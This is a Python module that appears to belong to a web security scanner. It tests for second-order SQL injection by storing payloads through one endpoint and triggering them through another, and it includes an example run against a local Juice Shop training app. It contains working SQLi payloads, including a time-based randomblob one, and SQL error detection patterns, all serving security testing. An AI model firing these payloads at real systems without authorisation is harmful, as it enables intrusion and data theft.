"""
Second-Order SQLi Engine — framework for detecting second-order SQLi.

Second-order = payload is STORED somewhere (DB, file, session), then
later EXECUTED when the app reuses that stored data in an SQL context.

Generic 2-phase test:
    Phase 1 (STORE):   send payload to a "store" endpoint
    Phase 2 (TRIGGER): hit a "trigger" endpoint that reuses the stored value

Detection:
    - SQL error in trigger response
    - Time delay in trigger response (if payload has randomblob/SLEEP)
    - Content anomaly (marker in response, e.g., SQL error text)

For Juice Shop specifically, common second-order flows (mostly negative):
    - Register with SQLi in profile → login → profile fetch
        (email validator blocks quote chars)
    - Submit review with SQLi → admin views reviews
        (reviews are rendered as HTML, not re-queried)
    - Update profile → admin view

So Juice Shop is EXPECTED to return negative on these flows.
Other targets (legacy apps, older CMS) may work.
"""

import re
import time

SQL_ERROR_PATTERNS = [
    r"sql syntax", r"sqlite_error", r"mysql_fetch", r"mysqli_",
    r"pg_query", r"ora-\d{5}", r"microsoft ole db",
    r"unclosed quotation mark", r"syntax error at or near",
    r"sqlstate\[", r"invalid query", r"no such table",
]
SQL_ERROR_RE = re.compile("|".join(SQL_ERROR_PATTERNS), re.IGNORECASE)


def _send(url: str, method: str = "GET", headers: dict = None,
          data=None, timeout: int = 15):
    from .request_helper import send_request
    response, elapsed, _error = send_request(method, url, data, headers, timeout)
    return response, elapsed


def _fill_placeholder(body, payload: str):
    """Replace '{payload}' in body (dict or str) with actual payload."""
    if body is None:
        return None
    if isinstance(body, dict):
        return {k: str(v).replace("{payload}", payload) for k, v in body.items()}
    return str(body).replace("{payload}", payload)


def test_second_order(
    store_url: str,
    store_method: str = "POST",
    store_body=None,
    store_headers: dict = None,
    trigger_url: str = None,
    trigger_method: str = "GET",
    trigger_body=None,
    trigger_headers: dict = None,
    payloads: list = None,
) -> dict:
    """Run a generic second-order SQLi test.

    Returns:
        {
            "confirmed": bool,
            "payload": str,
            "phase": str,          # "store" or "trigger"
            "evidence": str,
            "elapsed": float,
        }
    """
    if payloads is None:
        payloads = [
            "test' OR 1=1--",
            "test'",
            "test' AND randomblob(100000000)--",
        ]

    if not trigger_url:
        return {"confirmed": False, "payload": None,
                "phase": None, "evidence": "trigger_url is required",
                "elapsed": 0.0}

    t0 = time.monotonic()

    for payload in payloads:
        # --- Phase 1: STORE ---
        body_stored = _fill_placeholder(store_body, payload)
        _send(store_url, store_method,
              headers=store_headers, data=body_stored)

        # --- Phase 2: TRIGGER baseline (timing) ---
        trigger_body_stored = _fill_placeholder(trigger_body, payload)
        resp_t, elapsed_t = _send(trigger_url, trigger_method,
                                  headers=trigger_headers,
                                  data=trigger_body_stored)

        if resp_t is None:
            continue

        # --- Check 1: SQL error in trigger response ---
        body = resp_t.text or ""
        m = SQL_ERROR_RE.search(body)
        if m:
            return {
                "confirmed": True,
                "payload": payload,
                "phase": "trigger",
                "evidence": f"SQL error in trigger response: {m.group(0)!r}",
                "elapsed": round(time.monotonic() - t0, 2),
            }

        # --- Check 2: time-based ---
        if "randomblob" in payload and elapsed_t > 2.5:
            return {
                "confirmed": True,
                "payload": payload,
                "phase": "trigger",
                "evidence": f"trigger took {elapsed_t:.1f}s (time-based)",
                "elapsed": round(time.monotonic() - t0, 2),
            }

    return {
        "confirmed": False,
        "payload": None,
        "phase": None,
        "evidence": "no second-order SQLi detected",
        "elapsed": round(time.monotonic() - t0, 2),
    }


# ----------------------------------------------------------------------
# Example: Juice Shop "register → login → profile"
# ----------------------------------------------------------------------
def example_juice_shop():
    """Example second-order flow on Juice Shop (expected negative)."""
    return test_second_order(
        store_url="http://localhost:3000/api/Users",
        store_method="POST",
        store_headers={"Content-Type": "application/json"},
        store_body=(
            '{"email":"{payload}@test.com","password":"pass123"}'
        ),
        trigger_url="http://localhost:3000/rest/user/login",
        trigger_method="POST",
        trigger_headers={"Content-Type": "application/json"},
        trigger_body=(
            '{"email":"{payload}@test.com","password":"pass123"}'
        ),
    )


if __name__ == "__main__":
    print("Second-order SQLi example on Juice Shop")
    print("(expected: NOT confirmed — email validator blocks quotes)\n")

    r = example_juice_shop()
    if r["confirmed"]:
        print(f"✅ CONFIRMED  (phase={r['phase']})")
        print(f"   payload:  {r['payload']!r}")
        print(f"   evidence: {r['evidence']}")
    else:
        print(f"❌ NOT CONFIRMED")
        print(f"   evidence: {r['evidence']}")
    print(f"   elapsed: {r['elapsed']}s")